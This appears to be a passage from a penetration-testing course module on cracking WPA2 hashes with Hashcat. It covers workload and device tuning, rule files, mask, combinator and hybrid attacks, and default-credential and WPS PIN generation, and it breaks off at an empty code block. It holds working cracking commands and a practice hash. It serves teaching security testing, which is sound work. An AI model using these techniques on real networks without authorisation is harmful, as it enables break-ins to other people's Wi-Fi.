Hashcat supports different workload levels that control the power consumption and computational intensity of the cracking process. The Low workload level (`-w 1`) uses minimal resources and is suitable for systems with limited power. The Default level (`-w 2`) offers a balanced approach between performance and resource usage. The High level (`-w 3`) increases computation and power usage for faster results. Lastly, the Nightmare level (`-w 4`) pushes the system to its maximum capacity, delivering the highest speed at the cost of maximum power consumption. These options allow users to fine-tune their cracking performance based on available resources.

Hashcat offers four distinct workload profiles for GPU-based attacks:

- `Low`: Minimal power consumption and computational load, suitable for multitasking or running in environments with limited resources.
- `Default`: Balanced power consumption and computational effort, providing a compromise between speed and resource usage.
- `High`: Increased power consumption and computational intensity, designed for faster cracking at the cost of higher resource utilization.
- `Nightmare`: Maximum power consumption and computational load, prioritizing cracking speed over all other considerations.


For example, we can select the `High workload` level by using the `-w 3` argument in Hashcat. This setting increases both computational intensity and power usage, resulting in faster cracking performance compared to the default or low workload levels.


```shell
hashcat -m 22000 hash /opt/wordlist.txt -w 3

hashcat (v6.2.5) starting

You have enabled --force to bypass dangerous warnings and errors!
This can hide serious problems and should only be done when debugging.
Do not report hashcat issues encountered when using --force.

OpenCL API (OpenCL 2.0 pocl 1.8  Linux, None+Asserts, RELOC, LLVM 11.1.0, SLEEF, DISTRO, POCL_DEBUG) - Platform #1 [The pocl project]
=====================================================================================================================================
* Device #1: pthread-AMD EPYC 7302P 16-Core Processor, 1433/2930 MB (512 MB allocatable), 2MCU

Minimum password length supported by kernel: 8
Maximum password length supported by kernel: 63

INFO: All hashes found in potfile! Use --show to display them.

Started: Thu Aug 29 21:35:09 2024
Stopped: Thu Aug 29 21:35:09 2024
```

By default, Hashcat selects a workload profile suited to the available CPU or GPU. However, for better performance and resource control, manually setting the workload can optimize cracking speed and system utilization. Since higher workload levels increase resource usage, they should only be used on systems with reliable cooling and stability.

---


# CPU vs GPU Based Cracking

In this section, we will explore CPU-based cracking, GPU-based cracking, and combined CPU+GPU cracking using the Hashcat tool.

---

## 1. CPU-Based Cracking

While GPU-based cracking is typically faster due to its ability to handle parallel operations at scale, CPU-based cracking still plays a critical role, especially for hash types that are slow to compute or involve complex operations. CPUs excel at handling such instructions due to their more advanced control logic and instruction pipelines. We can instruct Hashcat to use the `CPU` for cracking by specifying the `-D 1` argument, as shown in the example below.

```shell
hashcat -m 22000 hash /opt/wordlist.txt -D 1
```

We can further bind hashcat to specific CPU cores using the `--cpu-affinity` flag. This allows finer control over which cores handle the cracking task.

```shell
hashcat -m 22000 hash /opt/wordlist.txt -D 1 --cpu-affinity=1,2,3,4
```

To control the number of threads hashcat uses, we can use the `--hook-threads` option.

```shell
hashcat -m 22000 hash /opt/wordlist.txt -D 1 --cpu-affinity=1,2,3,4 --hook-threads=8
```

- `--cpu-affinity`: Bind specific CPU cores for optimized performance
- `--hook-threads`: Specify the number of CPU threads Hashcat can hook into

---

## 2. GPU-Based Cracking

By default, Hashcat utilizes the `GPU` for cracking operations. However, to explicitly ensure GPU usage, we can include the `-D 2` flag. For maximum efficiency during the cracking process, it is highly recommended to enable optimized kernels using the `-O` or `--optimized-kernel-enable` option. Additionally, combining this with the `-w 4` flag sets the workload profile to `Nightmare`, which pushes the GPU to its highest power and computational capacity. This combination is ideal when speed and performance are critical, and sufficient hardware resources are available.

As detailed in the blog post [Unlocking Hashcat’s Full Potential](https://cyberdigi.medium.com/unlocking-hashcats-full-potential-how-gpu-optimization-reduced-cracking-time-by-85-a-wordlist-17565a7832c5), enabling `--optimized-kernel-enable (-O)` and setting the workload to `-w 4` ("Nightmare" mode) can dramatically reduce cracking time. In one case, these optimizations cut cracking time by `85%`, highlighting the performance gains of GPU tuning.


```shell
hashcat -m 22000 hash /opt/wordlist.txt --optimized-kernel-enable -w 4

hashcat (v6.2.5) starting

OpenCL API (OpenCL 2.0 pocl 1.8  Linux, None+Asserts, RELOC, LLVM 11.1.0, SLEEF, DISTRO, POCL_DEBUG) - Platform #1 [The pocl project]
=====================================================================================================================================
* Device #1: pthread-AMD EPYC 7302P 16-Core Processor, 1433/2930 MB (512 MB allocatable), 2MCU

Minimum password length supported by kernel: 8
Maximum password length supported by kernel: 63

3d90c798680867e1a13cb<SNIP>:020000000700:020000000500:<SNIP>

Session..........: hashcat
Status...........: Cracked
Hash.Mode........: 22000 (WPA-PBKDF2-PMKID+EAPOL)
Hash.Target......: /tmp/hash2
Time.Started.....: Sun Jun 22 08:20:20 2025, (0 secs)
Time.Estimated...: Sun Jun 22 08:20:20 2025, (0 secs)
Kernel.Feature...: Pure Kernel
Guess.Base.......: File (john.txt)
Guess.Queue......: 1/1 (100.00%)
Speed.#1.........:     4998 H/s (12.36ms) @ Accel:512 Loops:128 Thr:1 Vec:8
Recovered........: 1/1 (100.00%) Digests (total), 1/1 (100.00%) Digests (new)
Progress.........: 2967/12000 (24.73%)
Rejected.........: 919/2967 (30.97%)
Restore.Point....: 0/12000 (0.00%)
Restore.Sub.#1...: Salt:0 Amplifier:0-1 Iteration:0-1
Candidate.Engine.: Device Generator
Candidates.#1....: '#''#''#' -> Maria&*$
Hardware.Mon.#1..: Util: 27%

Started: Sun Jun 22 08:20:12 2025
Stopped: Sun Jun 22 08:20:22 2025
```

---

## 3. Using CPU and GPU Simultaneously

To maximize cracking speed, Hashcat can leverage both CPU and GPU in a single session. This allows better workload distribution, especially for large or complex attacks.

We can control which devices are used by specifying the device types with `-D`, and selecting individual device IDs with `-d`:

```shell
hashcat -m 22000 hash /opt/wordlist.txt -D 1,2 -d 1,2 --cpu-affinity=1,2,3,4 --hook-threads=8
```

- `-D 1,2`: Use both CPU (1) and GPU (2) device types
- `-d 1,2`: Use specific backend device IDs (e.g., CPU ID 1 and GPU ID 2)


---

#### Exercise

Crack the following WPA2 hash using the [top-1000](https://raw.githubusercontent.com/danielmiessler/SecLists/refs/heads/master/Passwords/Common-Credentials/Pwdb_top-1000.txt) wordlist using both CPU and GPU simultaneously.

```hash
WPA*02*5c9b6f3a0f364903bb19dc76f3e03a9b*020000000800*020000000900*485442*a69f727ad36d6f6b205d64080932da1f9b5630492ba20f233d05477086b04b6e*0103007502010a00000000000000000001613009d242bfff28e249291f784ec8d1cdbf4e2682fd7afadf493f2a87d3ef9f000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000001630140100000fac040100000fac040100000fac020000*80
```

Then, practice cracking the password while using CPU mode and GPU mode separately. Take note of the time difference between the two methods to better understand their performance impact.


# Hashcat Rules

---

Hashcat rules allow you to dynamically transform entries from a wordlist into countless password variations during runtime. This eliminates the need to store every permutation in a file, making password attacks more efficient and scalable.

![Wordlist transformation: "hackthebox" generates variations with rules: "Hackthebox," "h@ckth3box," "H@ckTh3box," "hackthebox1," "Hackthebox1!".](images/module-312-004.png)

---

## What Are Hashcat Rules?

Rules are sets of instructions applied to each `word` in a `wordlist`, generating variations through transformations like character substitutions, case changes, reversals, and symbol appending. By mimicking the kinds of modifications users commonly make to their passwords, these rules significantly expand our coverage and boost the chances of a successful crack. 

For example, rules have the ability to:

- Append/prepend characters (e.g., `Password` → `Password1`)
- Replace characters (`a` → `@`)
- Capitalize letters (`password` → `PASSWORD`)
- Reverse words (`password` → `drowssap`)

---

#### Hashcat Example Rule Operations


| <b>Rule</b>	|	 <b>Description</b>	|	 <b>Example</b> |
| ----------- | ----------- | ----------- |
|`c`    |	Capitalize the first character, lowercase the rest	|		password → Password |
|`C`	|	Lowercase the first character, uppercase the rest	|		password → pASSWORD |
|`t`	|	Toggle the case of all characters in word			|	password → PASSWORD |
|`T2`	|	Toggle the case of characters at position 3			|	password → paSsword |
|`$1`	|	Append 1 to the end					|		password → password1 |
|`^1`	|	Prepend 1 to the front				|			password → 1password |
|`r`	|	Reverse the word					|		password → drowssap |
|`sa@`	|	Substitute a with @					|		password → p@ssword |
|`d`	|	Duplicate the word					|		password → passwordpassword |
|`z5`	|	Duplicate first character 5 times	|				password → ppppppassword |
|`Z5`   |        Duplicate last character 5 times	|				password → passwordddddd |


The complete list of available rules can be found [here](https://hashcat.net/wiki/doku.php?id=rule_based_attack#implemented_compatible_function).

Words of length less than `N` can be rejected with `>N`, while words greater than `N` can be rejected with `<N`. Since WPA2 passwords must be between `8` and `63` characters in length, we can optimize our wordlist by filtering out words that do not meet this requirement. Specifically, we can use the `>8` rule to exclude words shorter than 8 characters and the `<63` rule to exclude those longer than 63 characters. 

A list of rejection rules can be found [here](https://hashcat.net/wiki/doku.php?id=rule_based_attack#rules_used_to_reject_plains).

---

### Creating Hashcat Rule

Let's consider a scenario where we want to create a Hashcat rule to convert the word `winteriscoming` into `W1nt3r1sc0m1ng!`. This transformation involves several steps.

- Capitalizing the first letter (`w → W`)
- Replacing specific characters: (`i → 1, e → 3, o → 0`)
- Appending an exclamation mark (`!`) at the end

To achieve this, we can create the following Hashcat rule:

```shell
cat hashcatrule

T0si1se3so0$!
```

Here is a quick breakdown of the rule's syntax:

- `T0` — Capitalize the character at position 0 (the first letter)
- `si1` — Substitute all instances of i with 1
- `se3` — Substitute all instances of e with 3
- `so0` — Substitute all instances of o with 0
- `$!` — Append ! to the end of the word


This rule can be saved in a file, and when used with Hashcat during a password cracking session, the transformations will be applied to the wordlist in real-time. 

```shell
cat wordlist

winteriscoming
```

```shell
cat hashcatrule

T0si1se3so0$!
```

We can test the Hashcat rule on a wordlist using the `-r` option along with `--stdout` to display the output.

```shell
hashcat -r hashcatrule wordlist --stdout

W1nt3r1sc0m1ng!
```

As demonstrated in the output above, the custom rule successfully transformed the word `winteriscoming` into `W1nt3r1sc0m1ng!` from the wordlist.

---

### Using Hashcat Rules

Hashcat has several built-in rule files available in the `rules/` directory:

```shell
ls -l /usr/share/hashcat/rules/

total 2576
-rw-r--r-- 1 root root    933 Jun 19 06:20 best64.rule
-rw-r--r-- 1 root root    633 Jun 19 06:20 combinator.rule
-rw-r--r-- 1 root root 200188 Jun 19 06:20 d3ad0ne.rule
-rw-r--r-- 1 root root 788063 Jun 19 06:20 dive.rule
-rw-r--r-- 1 root root 483425 Jun 19 06:20 generated2.rule
-rw-r--r-- 1 root root  78068 Jun 19 06:20 generated.rule
drwxr-xr-x 1 root root   2804 Jul  9 21:01 hybrid
-rw-r--r-- 1 root root 309439 Jun 19 06:20 Incisive-leetspeak.rule
-rw-r--r-- 1 root root  35280 Jun 19 06:20 InsidePro-HashManager.rule
-rw-r--r-- 1 root root  19478 Jun 19 06:20 InsidePro-PasswordsPro.rule
-rw-r--r-- 1 root root    298 Jun 19 06:20 leetspeak.rule
-rw-r--r-- 1 root root   1280 Jun 19 06:20 oscommerce.rule
-rw-r--r-- 1 root root 301161 Jun 19 06:20 rockyou-30000.rule
-rw-r--r-- 1 root root   1563 Jun 19 06:20 specific.rule
-rw-r--r-- 1 root root  64068 Jun 19 06:20 T0XlC-insert_00-99_1950-2050_toprules_0_F.rule
-rw-r--r-- 1 root root   2027 Jun 19 06:20 T0XlC-insert_space_and_special_0_F.rule
-rw-r--r-- 1 root root  34437 Jun 19 06:20 T0XlC-insert_top_100_passwords_1_G.rule
-rw-r--r-- 1 root root  34813 Jun 19 06:20 T0XlC.rule
-rw-r--r-- 1 root root 104203 Jun 19 06:20 T0XlCv1.rule
-rw-r--r-- 1 root root     45 Jun 19 06:20 toggles1.rule
-rw-r--r-- 1 root root    570 Jun 19 06:20 toggles2.rule
-rw-r--r-- 1 root root   3755 Jun 19 06:20 toggles3.rule
-rw-r--r-- 1 root root  16040 Jun 19 06:20 toggles4.rule
-rw-r--r-- 1 root root  49073 Jun 19 06:20 toggles5.rule
-rw-r--r-- 1 root root  55346 Jun 19 06:20 unix-ninja-leetspeak.rule
```


To apply a rule file to your wordlist in Hashcat, use the `-r` option followed by the path to the rule file. For example, to use `T0XlC.rule`, we would run the command like this:


```shell
hashcat -m 22000 wpa_hash wordlist.txt -r /usr/share/hashcat/rules/T0XlC.rule

hashcat (v6.1.1) starting...
<SNIP> 
                                              
Session..........: hashcat
Status...........: Cracked
Hash.Mode........: 22000 (WPA-PBKDF2-PMKID+EAPOL)
Hash.Target......: wpa_hash
Time.Started.....: Sun Jun 22 18:57:11 2025 (4 secs)
Time.Estimated...: Sun Jun 22 18:57:15 2025 (0 secs)
Kernel.Feature...: Pure Kernel
Guess.Base.......: File (wordlist.txt)
Guess.Mod........: Rules (/usr/share/hashcat/rules/T0XlC.rule)
Guess.Queue......: 1/1 (100.00%)
Speed.#1.........:     4550 H/s (2.06ms) @ Accel:256 Loops:128 Thr:1 Vec:8
Recovered........: 1/1 (100.00%) Digests (total), 1/1 (100.00%) Digests (new)
Progress.........: 2674150/4085000 (65.46%)
Rejected.........: 2655250/2674150 (99.29%)
Restore.Point....: 0/1000 (0.00%)
Restore.Sub.#1...: Salt:0 Amplifier:53-54 Iteration:0-1
Candidate.Engine.: Device Generator
Candidates.#1....: 123456789 -> g13916055158
Hardware.Mon.#1..: Util: 76%
```


There are a variety of publicly available, well-known rules and collections, such as:

| <b>Rule</b>	|	 <b>Description</b>	|	 <b>Link</b> |
| ----------- | ----------- | ----------- |
| `one-rule-to-rule-them-all` | One super rule that tops all the tests | [Link](https://github.com/stealthsploit/OneRuleToRuleThemStill/blob/main/OneRuleToRuleThemStill.rule)	 |
| `rules-collection`			| Largest collection of hashcat rule-files |	[Link](https://github.com/n0kovo/hashcat-rules-collection) |
| `nsa-rules`	 | Rules generated from cracked passwords |	[Link](https://github.com/NSAKEY/nsa-rules) |
| `Hob0Rules`	 | Rule based on statistics and industry patterns |	[Link](https://github.com/praetorian-inc/Hob0Rules) |


The following blogs offer valuable insights into crafting Hashcat rules and fine-tuning performance through benchmarking. They serve as solid references for anyone looking to better understand rule-based attacks and optimization techniques:

- [Better Hacking Through Cracking – Know Your Rules (TrustedSec)](https://trustedsec.com/blog/better-hacking-through-cracking-know-your-rules)
- [One Rule to Rule Them All (NotSoSecure)](https://notsosecure.com/one-rule-to-rule-them-all)
- [One Rule to Rule Them Still – New and Improved (INSECURITY)](https://in.security/2023/01/10/oneruletorulethemstill-new-and-improved/)

Feel free to explore these to enhance your understanding of Hashcat's capabilities and rule strategies.

---

## Moving On

Having a well-curated collection of wordlists such as `rockyou.txt`, `CrackStation`, `naz.api [Leak]`, combined with a strong set of rule files like `OneRuleToRuleThemStill`, `Dive`, `best64`, `Toxic`, `d3ad0ne`, and `InsidePro`, significantly increases the chances of success during real-world engagements. When supported by a powerful GPU, this setup can consistently crack a wide range of passwords. In the next section, we will explore mask attacks, which enable us to generate passwords that follow a specific pattern or structure.


# Mask Attacks

---

Mask attacks (`-a 3`) are designed to generate passwords that follow a specific pattern or structure. They are particularly effective when we have partial knowledge about the password, such as its length, known characters, or format. Here are a few common scenarios:

- The password is exactly 8 characters long, and the last character is a number
- The password consists only of alphabetic characters (letters)
- The password begins with the company name, followed by a numeric sequence

In many situations, we may have no information about the target password. However, any available insights, such as known patterns, specific character types, or restrictions imposed by poorly designed systems or applications, can significantly improve the efficiency of a mask attack. Mask attacks are a more refined form of brute-force attacks and operate using Hashcat's `attack mode 3`, which allows for testing password combinations that follow a defined structure.

A mask can be created using static characters (e.g., fixed prefixes like "Admin" or "2024"), ranges of characters (e.g. `[a-z]` or `[A-Z0-9]`), or placeholders which represent specific sets of characters. Below is a list of commonly used Hashcat placeholders for mask attacks:


| <b>Mask</b>	|	 <b>Description</b>	|	 <b>Example</b> |
| ----------- | ----------- | ----------- |
|`?l`    |	Lower-case ASCII letters	|		abcdefghijklmnopqrstuvwxyz |
|`?u`    |	Upper-case ASCII letters	|		ABCDEFGHIJKLMNOPQRSTUVWXYZ |
|`?d`    |	Digits	|		0123456789 |
|`?h`    |	Digits with lower-case ASCII letters	|		0123456789abcdef |
|`?H`    |	Digits with upper-case ASCII letters	|		0123456789ABCDEF |
|`?s`    |	Special characters	| «space»!"#$%&'()*+,-./:;<=>?@[\\]^_{|}~
| `?a` | Combination of ?l, ?u, ?d and ?s  | ?l?u?d?s |
| `?b` | All possible byte values  | ?l?u?d?s |


In Hashcat, lowercase letters are denoted by `?l`, uppercase letters by `?u`, digits by `?d`, and special characters by `?s`. Together, these four sets make up the full range of 95 printable ASCII characters. To simplify mask creation, Hashcat provides a shortcut: `?a`, which includes all four sets `?l`, `?u`, `?d`, and `?s`. This allows us to define broader character ranges with a single symbol, making mask definitions more concise and efficient.

---


## Fixed Length Brute Forcing

If we know the exact length of a password, we can use a mask to perform a fixed-length brute-force attack more easily.

For example, suppose we have the following information about the password:

- It is 14 characters long
- The first character is an uppercase letter
- The ninth character is a either digit or special character
- The last five characters are digits 

Based on this information, we can construct a mask that reflects the known structure. An example of such a mask would be: `?u?l?l?l?l?l?l?l?a?d?d?d?d?d`.

Here is a breakdown of the mask:

- `?u` represents an uppercase letter for the first character
- `?l` represents lowercase letters for the next seven characters
- `?a` represents any alphanumeric character or symbol for the last six characters
- `?d` represents digits for the last five characters


We can perform a mask attack using the `-a 3` option in Hashcat, which specifies attack mode 3 (mask attack). By defining a fixed-length mask, we guide Hashcat to generate and test password candidates that follow a specific pattern.

```shell
hashcat -m 22000 -a 3 wpa_hash '?u?l?l?l?l?l?l?l?a?d?d?d?d?d'
```

- Possible match: `Password@54321`

We can also perform brute-forcing with a full mask such as `?a?a?a?a?a?a?a?a?a?a?a?a?a?a`. While it is technically possible, it is highly impractical since it could take hundreds or even thousands of years depending on available hardware resources and performance. Instead, optimizing our mask significantly reduces cracking time and increases the chances of success within a realistic timeframe.


---


## Variable Length Brute Forcing

When the length of the password is unknown, we can use variable-length brute-force attacks. Once we define a suitable mask pattern in Hashcat, one challenge is ensuring that the mask covers the correct length. If the mask is shorter than the actual password, the brute-force attempt will not succeed.

To address this, Hashcat offers an `incremental mode` that allows the mask length to increase gradually during the attack. This feature makes it possible to target a range of password lengths, rather than relying on a single fixed length. This dramatically increases the likelihood of recovering the correct password.

---

#### Mask Increments

Hashcat allows us to perform password guessing starting from the `minimum` supported length up to the `maximum` kernel length for each specific hash type. For example, when dealing with `mode 22000` (used for WPA2-EAPOL message pairs or PMKID hashes), the password must be between `8 and 63` characters. However, in real-world scenarios, users rarely choose passwords on the higher end of that range. Most commonly, passwords tend to fall between `8 and 16` characters.

This is where the `--increment` option becomes useful. It enables us to define both the minimum and maximum lengths for our password guesses. We can then specify a mask that matches the maximum length, and Hashcat will intelligently generate guesses starting from the minimum length and gradually increase up to the maximum.


```shell
hashcat -a 3 -m 22000 wpa_hash --increment --increment-min 8 --increment-max=14 '?u?l?l?l?l?l?l?l?d?d?d?d?d?d'
```

In the above example, we configure Hashcat to perform a brute-force attack with passwords ranging from 8 to 14 characters in length, using carefully selected character sets.

Let's quickly summarize each of the command-line flags:

- `-m 22000`: Specifies the WPA2-PMKID/EAPOL hash type.
- `-a 3`: Specifies a mask attack.
- `--increment`: Enables incremental guessing.
- `--increment-min=8` : Starts guessing from 8 characters.
- `--increment-max=14`: Stops at 14 characters.


By using these character classes, we aim to mimic common user password patterns such as starting with a capital letter, followed by lowercase characters, and ending with numbers or special symbols. Here's how Hashcat interprets the mask over increasing lengths:

- `?u?l?l?l?l?l?l?l`        	→ Possible match: `Password`
- `?u?l?l?l?l?l?l?l?d `      	→ Possible match: `Password1`
- `?u?l?l?l?l?l?l?l?d?d`     	→ Possible match: `Password12`
- `?u?l?l?l?l?l?l?l?d?d?d`    	→ Possible match: `Password123`
- `?u?l?l?l?l?l?l?l?d?d?d?d`  	→ Possible match: `Password1234`
- `?u?l?l?l?l?l?l?l?d?d?d?d?d` 	→ Possible match: `Password12345`
- `?u?l?l?l?l?l?l?l?d?d?d?d?d?d` 	→ Possible match: `Password123456`


If a password is relatively short, there is a higher chance of recovering it quickly using a mask attack. However, as the length of the password increases, the number of possible combinations grows exponentially, making the attack significantly more time-consuming. Therefore, it is important to refine the mask as much as possible based on any known patterns. Whenever possible, it is recommended to try dictionary and rule-based attacks first, as they are generally more efficient and can yield results faster.

---

## Custom Character Sets

Mask increments allow us to perform variable-length brute-force attacks. But what if we know that the last five characters of the password are either digits or special characters?

One option is to use the built-in `?a` mask, which covers all four standard character types: lowercase (`?l`), uppercase (`?u`), digits (`?d`), and special characters (`?s`). However, an even better alternative is to define custom character sets tailored to what we know (or suspect) about the password structure.

For example, if we suspect the last character might be either a digit or a special character, we can define a custom set like this: `-1 ?d?s`.

Then, by using `?1` in the appropriate position within our mask, Hashcat will limit that position to only the characters defined in the custom set. 

```shell
hashcat -a 3 -m 22000 wpa_hash --increment --increment-min 8 --increment-max=14 -1 ?d?s '?u?u?u?u?u?u?u?u?1?1?1?1?1'
```

This approach allows for more targeted brute-force attempts and helps reduce the overall keyspace.

---


#### Creating and Using .hcchr Files

Instead of hardcoding custom character sets into the command line, we can save them into `.hcchr` files for reuse and readability.

Suppose we define two custom character sets:

- Set `?1`: Uppercase and lowercase letters, plus digits  
  (`abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789`)
- Set `?2`: Lowercase letters, special characters, and digits  
  (`abcdefghijklmnopqrstuvwxyz!@#$%&*-+0123456789`)
  
We can save these sets into two different `.hcchr` files to use with Hashcat.

```shell
echo 'abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789' > starterchars.hcchr
echo 'abcdefghijklmnopqrstuvwxyz!@#$%&*-+0123456789' > endchars.hcchr
```

Now, to run a brute-force attack where the first six characters come from set `?1` and the last six from set `?2`, with the total password length ranging from 8 to 12 characters, our command would be:

```shell
hashcat -a 3 -m 22000 wpa_hash --increment --increment-min=8 --increment-max=12 -1 starterchars.hcchr -2 endchars.hcchr ?1?1?1?1?1?1?2?2?2?2?2?2
```

Breaking down the components:

- `-1 starterchars.hcchr`: Custom set for ?1
- `-2 endchars.hcchr`: Custom set for ?2
- `?1?1?1?1?1?1?2?2?2?2?2?2`: Mask using both sets


---


#### Using Multiple Custom Charsets

If we want to define and use multiple custom character sets in a Hashcat mask attack, we can use the `-1`, `-2`, `-3`, and `-4` switches together to assign different sets.

- -1 abcdefghijklmn?d
- -2 ?H?s
- -3 ?dabcdef
- -4 charsets/special/Russian/ru_ISO-8859-5-special.hcchr

```shell
hashcat -a 3 -m 22000 wpa_hash -1 abcdefghijklmn?d -2 ?H?s -3 ?dabcdefghi -4 charsets/special/Russian/ru_ISO-8859-5-special.hcchr ?1?2?3?4?1?2?3?4
```


# Combinator Attacks

---

The dictionary attack is one of the most fundamental and widely used techniques in password cracking. It involves systematically testing each entry from a precompiled list of likely passwords, known as a dictionary or wordlist, until the correct one is found. These lists often contain real-world passwords from data breaches or reflect common patterns users tend to choose. To improve effectiveness, attackers may combine multiple wordlists or use what Hashcat refers to as ["combinator" attacks](https://hashcat.net/wiki/doku.php?id=combinator_attack), where entries from two separate lists are joined in various ways to generate more complex guesses. 

This approach works well because users often create passwords by combining simple, familiar words, such as "`welcomehome`" or "`hotelcalifornia`", under the mistaken belief that doing so adds sufficient complexity.

To demonstrate this attack, consider the following wordlists:

```shell
cat wordlist1

super
world
secret
```

```shell
cat wordlist2

hello
password
```

If given these two wordlists, Hashcat will create exactly `3 x 2 = 6` candidate passwords. Essentially, it will reproduce the behavior seen below.

```shell
awk '(NR==FNR) { a[NR]=$0 } (NR != FNR) { for (i in a) { print $0 a[i] } }' file2 file1

superhello
superpassword
worldhello
wordpassword
secrethello
secretpassword
```

---

## Performing the Attack

To launch a combinator attack with Hashcat, the `-a 1` option can be used, followed by the two wordlists we want to combine. Hashcat will concatenate entries from the first list with those from the second and begin the cracking process.


```shell
hashcat -m 22000 -a 1 wpa_hash wordlist1 wordlist2

hashcat (v6.1.1) starting...
<SNIP>

Dictionary cache hit:
* Filename..: wordlist1
* Passwords.: 3
* Bytes.....: 19
* Keyspace..: 6

The wordlist or mask that you are using is too small.
This means that hashcat cannot use the full parallel power of your device(s).
Unless you supply more work, your cracking speed will drop.
For tips on supplying more work, see: https://hashcat.net/faq/morework

Approaching final keyspace - workload adjusted.  

3d90c798680867e1a13cb411c67a14a5:02000000070<SNIP>
                                                 
Session..........: hashcat
Status...........: Cracked
Hash.Mode........: 22000 (WPA-PBKDF2-PMKID+EAPOL)
Hash.Target......: wpa_hash
Time.Started.....: Fri Aug 28 22:05:51 2020, (0 secs)
Time.Estimated...: Fri Aug 28 22:05:51 2020, (0 secs)
Guess.Base.......: File (wordlist1), Left Side
Guess.Mod........: File (wordlist2), Right Side
Speed.#1.........:       42 H/s (0.02ms) @ Accel:1024 Loops:2 Thr:1 Vec:8
Recovered........: 1/1 (100.00%) Digests
Progress.........: 6/6 (100.00%)
Rejected.........: 0/6 (0.00%)
Restore.Point....: 0/3 (0.00%)
Restore.Sub.#1...: Salt:0 Amplifier:0-2 Iteration:0-2
Candidates.#1....: superhello -> secretpassword
```

As penetration testers, combination attacks are another valuable technique to include in our toolkit. However, it's also important to recognize that simply combining two words does not always result in a stronger wordlist.


---

## Moving On

In the next section, we will explore hybrid attacks, an advanced variation of the combinator attack. This technique combines a dictionary wordlist with a mask pattern, enhancing the wordlist and allowing for more targeted password cracking.


# Hybrid Mode

---

Hybrid mode is a powerful extension of the combinator attack that combines a wordlist with a mask to more precisely target specific password formats. It is especially effective when we have partial knowledge of the password structure, such as knowing it ends in a year, or when working within the constraints of a known password policy. The attack modes used for hybrid attacks are as follows:

- `-a 6`: Dictionary + Mask
- `-a 7`: Mask + Dictionary

These modes are ideal for targeting password formats like `autumn2022`, `123Password`, or other predictable combinations.

---

### Mode 6: Dictionary Followed by Mask

In this mode, each word from the dictionary is appended with a mask pattern.

```shell
hashcat -a 6 -m 22000 wpa_hash wordlist.txt ?d?d?d

hashcat (v6.1.1) starting...

3d90c738680867e2a13cb411c67<SNIP>:020000000700:020000000500:HTB:babygirl997
                                                          
Session..........: hashcat
Status...........: Cracked
Hash.Mode........: 22000 (WPA-PBKDF2-PMKID+EAPOL)
Hash.Target......: wpa_hash
Kernel.Feature...: Pure Kernel
Guess.Base.......: File (john.txt)
Guess.Queue......: 1/1 (100.00%)
Speed.#1.........:     4998 H/s (12.36ms) @ Accel:512 Loops:128 Thr:1 Vec:8
Recovered........: 1/1 (100.00%) Digests (total), 1/1 (100.00%) Digests (new)
Progress.........: 2967/12000 (24.73%)
Rejected.........: 919/2967 (30.97%)
Restore.Point....: 0/12000 (0.00%)
Restore.Sub.#1...: Salt:0 Amplifier:0-1 Iteration:0-1
Candidate.Engine.: Device Generator
Candidates.#1....: '#''#''#' -> Maria&*$
Hardware.Mon.#1..: Util: 27%

```

This will try combinations like `password123` and `welcome456`, where the mask (`?d?d?d`) places three digits at the end of each dictionary word.

---

### Mode 7: Mask Followed by Dictionary

In this mode, the mask comes first and is followed by each word from the dictionary.


```shell
hashcat -a 7 -m 22000 wpa_hash ?d?d?d wordlist.txt

hashcat (v6.1.1) starting...

3d90c738680867e2a13cb411c67<SNIP>:020000000700:020000000500:HTB:997babygirl
                                                          
Session..........: hashcat
Status...........: Cracked
Hash.Mode........: 22000 (WPA-PBKDF2-PMKID+EAPOL)
Hash.Target......: wpa_hash
Kernel.Feature...: Pure Kernel
Guess.Base.......: File (john.txt)
Guess.Queue......: 1/1 (100.00%)
Speed.#1.........:     4998 H/s (12.36ms) @ Accel:512 Loops:128 Thr:1 Vec:8
Recovered........: 1/1 (100.00%) Digests (total), 1/1 (100.00%) Digests (new)
Progress.........: 2967/12000 (24.73%)
Rejected.........: 919/2967 (30.97%)
Restore.Point....: 0/12000 (0.00%)
Restore.Sub.#1...: Salt:0 Amplifier:0-1 Iteration:0-1
Candidate.Engine.: Device Generator
Candidates.#1....: '#''#''#' -> Maria&*$
Hardware.Mon.#1..: Util: 27%
```
  
This attempts patterns like `123password` and `456welcome`. The mask (`?d?d?d`) adds three digits at the beginning of each dictionary word.

---

While most people focus on dictionary-based attacks, mask and hybrid attacks can be highly effective and are often underused. A common hybrid example is appending a year (e.g., `2024`) to each word in a dictionary. Brute-force attacks also have their place, especially with fast hashes, or wherever it is feasible to exhaust the entire keyspace for passwords before shifting focus to longer ones.


# Generating Default Credentials

---

When assessing a wireless network, identifying whether the SSID is set to a factory default can provide valuable information. SSIDs that follow vendor-specific naming patterns, such as `Netgear05` or `Netgear50`, often expose the manufacturer. This knowledge allows us to investigate how default credentials are generated for that specific brand, which in turn helps us craft smarter, more targeted wordlists. If the SSID appears to be customized or does not clearly indicate the manufacturer, we can still attempt to determine the vendor by referencing public databases such as the IEEE OUI directory.

Default credentials are commonly obtained in two ways:

- By identifying the `vendor` and applying known default credentials or logic used by that vendor for password generation.
- By checking whether WPS (Wi-Fi Protected Setup) is enabled on the target network. If WPS is active, [wpspin](https://github.com/drygdryg/wpspin) can generate the default WPS PIN or possible WPS PINs, based on the network's BSSID.


---

### Performing Vendor Lookup

By conducting a vendor lookup, we can increase the likelihood of discovering a valid password or WPS pin for the target access point. This approach takes advantage of known default credentials and password-generation schemes used by specific vendors. When used strategically, it can accelerate bruteforce efforts and lead to the successful retrieval of the WPA-PSK, granting access to the secured wireless network. To begin, we use `airodump-ng` to scan nearby wireless networks and identify our target. This scan provides important details such as the BSSID (MAC address) of the target network, which is required for further steps in the attack process.


```shell
airodump-ng wlan0mon -c 1 --essid HackTheBox-Wifi

 CH  1 ][ Elapsed: 0 s ][ 2025-06-27 21:17 

 BSSID              PWR RXQ  Beacons    #Data, #/s  CH   MB   ENC CIPHER  AUTH ESSID
 9C:C9:EB:CD:33:21  -28   0       25        2    0   1   54   WPA2 CCMP   PSK  HackTheBox-Wifi

 BSSID              STATION            PWR   Rate    Lost    Frames  Notes  Probes
 9C:C9:EB:CD:33:21  D8:D6:3D:EB:29:D2  -29    0 -54      0        1  
```

Next, we can use `grep` to search the `/var/lib/ieee-data/oui.txt` file using the first part of the target network's BSSID. This returns information about the associated manufacturer.


```shell
